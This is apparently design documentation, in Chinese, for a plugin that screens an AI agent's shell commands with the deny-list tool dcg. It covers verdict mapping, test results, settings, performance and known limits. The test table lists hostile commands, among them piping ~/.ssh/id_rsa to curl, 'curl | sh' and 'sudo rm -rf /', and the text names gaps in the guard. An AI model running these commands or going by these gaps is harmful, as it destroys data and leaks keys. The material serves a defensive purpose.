# Shell 守卫：行为细节

安装与配置分别见 [AI-INSTALL.md](AI-INSTALL.md) 与 [CONFIG.md](CONFIG.md)。本文说明插件在运行时的行为、验证结果与边界。

## 工作方式

- 在 `tools/pre-execute` 最早阶段注册，取出待执行工具的命令字符串。工具名在 `tools` 中，或参数里带命令且 `matchUnlistedTools` 开启，都会进入判定；
- 调用 `dcg --robot test --stdin --format json --dialect <posix|ps> --config <policy.toml>`，命令经 stdin 传入；
- 判定为 `allow` 时，用另一种方言再判一次，取更严的结果（`crossCheckDialects`）；
- 按最终 `decision` 决定放行、转交审批或拒绝；
- 判定达到记录等级时写入一行审计记录（默认警告及以上，`audit.record`），含 `matchedBy`（按工具名还是按参数命中）与 `dialect`，复核过的另有 `crossCheck`。

工具名与实际执行器可能不一致（例如名为 `pwsh` 的工具底层跑 bash），这时按名字选的方言就是错的语法。`eval "$(…)"` 这类构造在 PowerShell 语法下不构成可疑结构，在 POSIX 语法下会命中 `heredoc.posix:eval-dynamic`——只按一次方言判会漏。复核只对 `allow` 生效：拒绝已经拦住了命令，没必要再花一次子进程。

覆盖工具默认 `bash`、`pwsh`、`ops_bash`、`ssh_exec`，由 `tools` 调整。`bash`、`pwsh` 是 DSH 的工具名（Windows 上 `bash` 通常由 `dsh-gitbash-shell` 这类插件提供 Git Bash，Linux 与 macOS 上由 DSH 自带的 `tool-bash` 提供），`ops_bash` 来自 `dsh-ops`，`ssh_exec` 来自 `@linxin666/dsh-ssh`。命令取自工具参数中的 `command` 字段；仅提供 `script_path` 时读取该文件内容（上限 256 KiB，含 NUL 字节、超限或空文件一律拒绝）后再判定。

`--dialect` 按工具选择：POSIX 系工具为 `posix`，`pwsh` 为 `ps`。单次判定超时 3000 ms，并发上限 4。

`dcg` 以子进程方式调用，不驻留，因此每条命令产生一次进程启动开销，见「性能」。子进程继承调用方的环境，只剥掉 `DCG_*`：那些是 dcg 自己的开关（策略文件、失败模式、bypass 等），被守卫的 shell 能设置它们就等于能给自己开绿灯。其余变量原样继承，包括密钥——dcg 是本地离线二进制，这一层不做环境隔离；要藏的是命令原文，见「已知限制」里的审计脱敏。

## 边界

本插件不是沙箱，也不约束文件路径。文件工具（`write`、`edit` 及原生文件操作）不在其范围内，路径能否写入由 DSH 沙箱决定。三层职责如下：

| 层 | 负责的问题 | 由谁实现 |
|---|---|---|
| 路径边界 | 可写到哪里 | DSH 沙箱（`sandbox/mode`） |
| 命令语义 | 边界内这条命令是否危险 | 本插件 + `dcg` |
| 事后恢复 | 已发生的操作如何回滚 | 检查点 / rewind 一类插件 |

两处无法覆盖的情形：

- **读取与出网**。`cat ~/.ssh/id_rsa | curl -d @- ...` 中的读取与发送均不在 `dcg` 判定范围内。
- **远端执行**。`ssh_exec` 的命令字符串会被判定，但 `dcg` 使用本地路径语义，基于本地路径的规则对远端主机不成立。

`dcg` 采用 deny-list：未收录的破坏方式、刻意构造的混淆可能绕过。该层降低风险，不构成完整防护。

## 判定映射

| `dcg` 判定 | 插件动作 | 配置项 |
|---|---|---|
| `allow` | 执行 | — |
| `deny` | 拒绝，理由含 `rule_id` 与 `dcg` 给出的说明 | `dcg` 策略 |
| `ask` | 转交 DSH 审批流程 | `onAsk` |
| `warn` / `log` | 执行并记录 | `onWarn` |
| `indeterminate` | 拒绝 | `failClosed` |
| 未知判定词 | 拒绝 | `failClosed` |
| 超时 / 崩溃 / 非 JSON | 拒绝 | `failClosed` |
| 策略加载失败（`configuration_error`） | 拒绝 | 不受 `failClosed` 影响 |

无法判定时默认拒绝，与 DSH 沙箱一侧保持一致（沙箱不可用时返回 `SANDBOX_UNAVAILABLE`，而不是无约束执行）。策略加载失败单独处理：该情形说明门禁自身异常，即使 `failClosed: false` 也不放行。

`onAsk` 默认 `ask`。DSH 在 `danger-full-access` 权限档下将审批策略设为 `never`，此时 `ask` 会被自动拒绝，不产生弹窗；需要弹窗时应使用 `read-only` 或 `workspace-write`。

`ask` 这一档只在 `dcg` 真的返回 `ask` 时出现在记录里。默认策略下它不会返回：插件不写 `[policy]` 时，`dcg` 按严重度给出 `allow` / `warn` / `log` / `deny`；要出现 `ask`，需把 `policy.defaultMode` 或某个 `policy.packModes` 显式配成 `ask`。因此默认配置下「需审批」筛选项总是空的，这不是缺陷。

## 实测行为

`dcg` 0.17.0，插件默认配置（未设置 `policy.defaultMode`，采用 `dcg` 的严重度分级）：

| 命令 | `dcg` 判定 | 严重度 · 规则 | 插件结果 |
|---|---|---|---|
| `ls -la`、`git status`、`echo hello` | allow | — | 执行 |
| `chmod 777 secret.txt` | allow | — | 执行 |
| `cat ~/.ssh/id_rsa \| curl -d @- …` | allow | — | 执行 |
| `git stash drop` | warn | medium · `core.git:stash-drop` | 执行并记录 |
| `rm -rf ./build` | deny | high · `core.filesystem:rm-rf-general` | 拒绝 |
| `rm -r dist` | deny | high · `core.filesystem:rm-recursive-general` | 拒绝 |
| `chmod -R 777 .` | deny | high · `system.permissions:chmod-777` | 拒绝 |
| `find . -name "*.log" -delete` | deny | high · `core.filesystem:find-delete-general` | 拒绝 |
| `git reset --hard` | deny | critical · `core.git:reset-hard` | 拒绝 |
| `git push --force origin master` | deny | critical · `core.git:push-force-long` | 拒绝 |
| `git clean -fdx` | deny | critical · `core.git:clean-force` | 拒绝 |
| `sudo rm -rf /` | deny | critical · `core.filesystem:rm-rf-root-home` | 拒绝 |
| `psql -c "DROP TABLE t"` | deny | high · `database.postgresql:drop-table` | 拒绝 |
| `docker system prune -af` | deny | high · `containers.docker:system-prune` | 拒绝 |
| `kubectl delete deployment api` | deny | high · `kubernetes.kubectl:delete-workload` | 拒绝 |
| `npm publish` | deny | high · `package_managers:npm-publish` | 拒绝 |
| `curl -s http://x \| sh` | deny | high · `heredoc.posix:pipeline-consumer` | 拒绝 |

结果由 `dcg` 的规则产生，插件未硬编码任何命令。启用 `database`、`kubernetes`、`cloud` 等额外规则包会改变覆盖范围。

## 设置页

**设置 → Shell 守卫** 提供：

- 总开关；
- `dcg` 的版本、路径与来源（托管 / 配置 / PATH），以及「检查是否可用」「校验版本和校验码」；
- 策略：「判定为危险时」五个选项（`dcg` 默认 / 一律拒绝 / 询问 / 只警告 / 只记录），每项附说明；
- 方言复核：双重判断（默认，两种语法各判一次）与单次判定（只按工具名的方言判一次），每项附说明；
- 额外规则包：按分类勾选；
- 日志设置（常驻，不折叠）：记录开关、记录等级（低于该级不写入，附一句说明）、显示的等级（四项排一行）、保留天数与最多条数并排、「保存」。前三项改动即写回配置，保留上限仍需点「保存」。
- 判定记录：标题带累计条数；展开后上方是等级图例与「清空日志」（同一行、右对齐），中间是按设置切出的记录列表（本地时间、等级着色、命令原文、规则 id），底部是「显示条数」（20 / 50 / 100）。

页面修改通过 DSH 的 config editor 写回 profile 配置，与手写 `cordis.patch.yml` 等价；编辑普通字段会让这个插件重启一次并重新自检，不需要重启 DSH。`policy.packModes`、`policy.observeUntil`、`dryRun`、`maxConcurrent`、`matchUnlistedTools` 未提供界面入口。

开关与状态是两件事：`enabled` 是 profile 里写下的意图，`/status` 另报 `gate.phase`——`disarmed`（未装入）、`installed`（监听已挂上、还没自检）、`armed`（自检通过）、`degraded`（自检失败，按 fail-closed 全部拒绝）。设置页在总开关下面显示这一行，避免"开关显示已开启"被读成"已经在保护"。

页面数据来自插件挂载的四条 loopback 路由（`/api/dsh-shell-dcg/status|packs|action|config`）。四条都要求请求来自本机，并通过 DSH 的 `ctx.connection` 校验 Host/Origin 与浏览器会话（签名 cookie）——只做 loopback 检查不够：被这个插件管辖的 shell 工具本身就跑在同一台机器上，一条本地 `curl` 就能把守卫关掉、把审计清空，等于守卫被它管辖的东西解除武装。没有 connection 服务的 Host（`ctx.connection` 缺失）直接拒绝请求并回 503，**不降级**成裸 loopback：路由表里有 `/config` 和 `/action`，降级等于把「关守卫」开放给本机任意进程。两条写入路由（`action`、`config`）另要求 `Content-Type: application/json`，挡住浏览器里任意站点用 `text/plain` 简单请求发来的跨站写入；不满足分别返回 413、415 或 403。请求体超过 64 KiB 直接回 413（不再 destroy 连接），`install` 动作有 60 秒冷却。使用自有路由而非 Remote 命名空间，原因是 bundle 无法在运行期新增 Remote 命名空间。

「校验版本和校验码」按需执行，不在启动时跑：算出本机二进制的 SHA-256，先查随包发布的 `data/checksums.json`，再查 `$DSH_HOME/dsh-shell-dcg/checksums.json`（上次下载核对后学到的，0600、原子写入），有记录就直接比对；没有记录才按 `dcg --version` 报出的版本下载对应平台的发布产物、解包、比对二进制，成功后把结果写进本地表，下次不再下载。上游不签名、`SHA256SUMS` 只覆盖压缩包，所以它证明的是「这个文件就是那一版发布的二进制」——挡得住安装后被替换、下错平台或版本；挡不住能同时改写二进制和缓存的本机攻击者，也挡不住上游账号被攻破。校验码由 Compat snapshot 工作流里的 `tools/checksums.mjs` 生成。

## 性能

单次 `dcg` 调用的开销（进程启动 + 评估），每条命令 100 次：

| 命令 | 最小 | 中位数 | p90 | 最大 |
|---|---|---|---|---|
| `ls -la`（allow） | 24.6 ms | 26.0 ms | 27.3 ms | 33.7 ms |
| `rm -rf ./build`（deny） | 25.4 ms | 26.5 ms | 29.9 ms | 32.3 ms |
| `git reset --hard`（deny） | 31.6 ms | 32.8 ms | 33.7 ms | 41.9 ms |

整条工具调用（含门禁自身开销）在两种复核模式下的差别只出现在放行路径：

| 复核模式 | 放行（中位 / p90） | 拒绝（中位） |
|---|---|---|
| 单次判定 `crossCheckDialects: never` | 39.1 / 41.8 ms | 39.8 ms |
| 双重判断 `crossCheckDialects: on-allow`（默认） | 78.6 / 85.4 ms | 40.2 ms |

结论：复核只发生在判定为 `allow` 之后，因此放行路径约翻倍，拒绝路径基本不变。按每天 300 条命令、九成放行估算，一天多出的时间约 10 秒。设置页可在两种模式之间切换；需要速度、且确认工具名与实际执行器一致时选单次。

该成本主要来自 `dcg` 自身启动。批量调用受 `maxConcurrent`（默认 4）约束，不会形成并发进程风暴。

## 常见问题

**拒绝理由出现 `SHELL_DCG_NOT_READY`**
`dcg` 未就绪。理由中会指出未通过项：二进制缺失、版本过低或探针失败。修复后重试；需临时恢复工作可关闭 `enabled`。

**误报过多**
按规则包降级：`policy.packModes: { "core.git": "warn" }`。
单条放行：命令被拒时 `dcg` 会给出 `allow-once` 码，在终端执行 `dcg allow-once <码>`。

**希望先观察一段时间**
设置 `policy.defaultMode: log`（规则命中后只记一条、不改判定），或 `dryRun: true`（规则照判，但 deny/ask 一律放行，记录里写 `wouldBe`/`applied`，策略文件不动）。

**终端中的 dcg 与 DSH 中的判定不一致**
设计如此。插件通过 `--config` 指向自动生成的 `generated\policy.toml`；终端直接运行 `dcg` 读取用户配置（Windows 为 `%USERPROFILE%\.config\dcg\config.toml`）。两者互不影响。若需一致，将包列表写入 `policy.packs`。

**启用后没有任何判定记录**
`enabled` 默认为 `false`；本地目录安装修改代码后需重装或重启。

**「安装 dcg」在企业网络下失败**
TLS 拦截所致。手动下载 `dcg` 的 release 资产并解包，再用 `dcgPath` 指定。

## 磁盘上的东西

```
%DSH_HOME%\dsh-shell-dcg\
  bin\<版本>\dcg.exe        托管安装的二进制（可选）
  generated\policy.toml     由配置生成的策略，每次启动重写，勿手改
  audit\YYYY-MM-DD.jsonl    每日判定记录
```

## 卸载

在 Plugins 页面移除，或：

```
plugin_manager { action: "remove_bundle", target: "dsh-shell-dcg" }
```

`%DSH_HOME%\dsh-shell-dcg\` 可保留（策略与审计记录）或删除。

## 持续集成与发布

| 环节 | 做什么 |
|---|---|
| `npm test` | 四个测试文件各起一个进程：`entry`（`index.js`、`client.js` 真的能被加载并注册）、`gate`、`http`、`smoke`。一个文件失败不再遮蔽其余文件的结论。 |
| `npm run check:pack` | 把 `npm pack` 的实际清单与磁盘推导出的集合双向比对：`files` 里每个 glob、`main`／`exports`／`icon`／`dsh.bundle.patch` 指到的路径，以及 `lib/`、`locale/`、`docs/` 的全部文件。少一个、多一个都失败；`test/`、`tools/`、`.github/`、`assets/` 若进了 tarball 报 forbidden。 |
| CI 矩阵 | Windows 是主力：`windows-latest` × Node 20／22／24 三条都挡合并；`ubuntu-latest` × Node 22 只做 canary（`continue-on-error`），红了不拦发布。push 到 `main`、PR、手动触发各跑一次；同一 ref 有新运行即取消旧的。macOS 不跑。 |
| 真实 `dcg` | PR 与手动触发时，Windows（挡合并）与 Ubuntu（canary）各起一个 job：`tools/ci-install-dcg.mjs` 下载钉住的 0.17.0、校验 SHA-256、把目录写进 `PATH`，然后跑 `npm run test:live`（`arm()`、二进制查找、版本门、doctor、策略生成、审计落盘、判定映射全走真二进制）。与矩阵并行，不占关键路径；不涉及任何 secret，fork 的 PR 也能跑。 |
| dcg 兼容快照 | `test/compat/` 存每个 `dcg` 版本的判定快照（331 条命令 × 两个配置族：`plugin` 是默认安装实际生效的配置，`all` 是全部规则包启用）。CI 只做离线校验：快照头部与语料/包目录一致、同族相邻版本逐条相等（`minVersion` 之上的断裂直接失败）、每个规则包至少被 3 条命中。新增版本时跑 `node tools/compat.mjs snapshot <bin> --family plugin` 与 `--family all` 各一次并提交；没有 Ubuntu 机器时用 **Compat snapshot** 工作流：它按 `minVersion` 及以上、仓库里还没有快照的版本一次补齐，推一个分支（仓库未允许 Actions 建 PR，PR 需自己开），校验在同一个 run 内完成。 |
| 发布 | 推 `v<版本>` tag 触发 `release.yml`：校验 tag 与 `package.json` 一致 → 跑 `npm test` 与 `check:pack` → `npm stage publish --provenance` **暂存**。凭据来自 npm trusted publishing（OIDC），仓库里不存 `NPM_TOKEN`，trust relationship 也只授 `--allow-stage-publish`；版本真正上线要有人批准（`npm stage approve <stage-id>`，或包页面的 Staged 区），版本号带 `-` 的暂存到 `next`。 |

## 关于 dcg

**不设 `default_mode` 时按严重度分级。** 规则命中后：`critical` / `high` 拒绝、`medium` 警告后放行、`low` 仅记录。插件只在 `policy.defaultMode` 明确配置时才写这一行。

**包是增量的。** `[packs] enabled` 只追加，`core.*` 始终生效；`dcg` 另有 `[packs] disabled` 用于关闭非 core 包，本插件未暴露该开关。默认写入的是 `database` 与 `package_managers`——`dcg` 自身默认只启用核心包，若不追加这两组，README 判定表里的 `psql … DROP TABLE` 与 `npm publish` 在全新安装上会放行。

**兼容性由快照证明。** `test/compat/` 记录 0.16.0、0.17.0、0.17.1 三个版本对同一批命令的判定，逐条相等；任何一个新版本与前一版出现差异，CI 就会要求抬 `minVersion` 或显式改语料。

**安装只接受钉住的版本。** 版本与各平台 SHA-256 写在 `lib/install.js`（当前 0.17.0），摘要不匹配即丢弃；升级需更新该表并重新发版。

## 已知限制

- **仅判命令字符串。** `script_path` 形式会读取文件内容后判定，上限 256 KiB。
- **存在时间窗。** 读取脚本内容与实际执行之间，若文件被改写，判定结果可能过期。
- **不判文件工具，不做路径约束。**
- **`dcg` 采用 deny-list。** 未收录的破坏方式、刻意构造的混淆可能绕过。
- **命令拼接由 `dcg` 解析。** 其无法解析的形式返回 `indeterminate`，本插件按拒绝处理，复杂单行命令可能被误拦。
- **`/tmp` 下的 `rm -rf` 放行。** `dcg` 对 `rm -rf` 在 `/tmp`、`/var/tmp` 的子目录下明确允许；`ssh_exec` 按本地路径语义判定，因此远端主机上的 `rm -rf /tmp/x` 不会被拦。
- **未在 macOS 与 Linux 上实测。**
- **摘要未逐平台核对。** `lib/install.js` 中的 SHA-256 取自 release 的 `SHA256SUMS`，除当前使用平台外未逐一校验。
- **无版本更新提醒。** `minVersion` 只拦截过低版本。
- **审计记录默认保存命令原文。** 需要时关闭 `audit.keepCommandText`。落盘前会脱敏：`Authorization: Bearer …`、`NAME=value` 形式的 token/密码/密钥、URL 里的 `user:pass@`、以及 `sk-…`/`ghp_…`/`AKIA…`/`xox?-…` 这类已知形状，都替换成 `***`。`script_path` 调用按结果记录：放行的和命令一样（不记路径），没放行的记脚本路径，拒绝时还记下命中的那一行。关闭审计就是停止读写入，页面显示无记录。
